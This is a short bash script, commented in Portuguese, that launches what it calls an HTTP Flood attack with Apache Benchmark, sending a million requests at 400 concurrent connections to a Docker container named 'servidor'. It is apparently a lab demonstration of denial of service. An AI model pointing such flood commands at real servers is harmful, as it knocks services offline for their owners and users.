#!/bin/bash
echo "Iniciando ataque HTTP Flood contra o servidor..."

# Comando ab (Apache Benchmark) para realizar o ataque HTTP Flood
# O alvo é o container 'servidor', que será resolvido pelo Docker
# -n 1000000: Número total de requisições a serem feitas.
# -c 400: Nível de concorrência. Quantas requisições fazer simultaneamente.
# http://servidor/: A URL do alvo. 'servidor' é o nome do nosso container web.

ab -n 1000000 -c 400 http://servidor/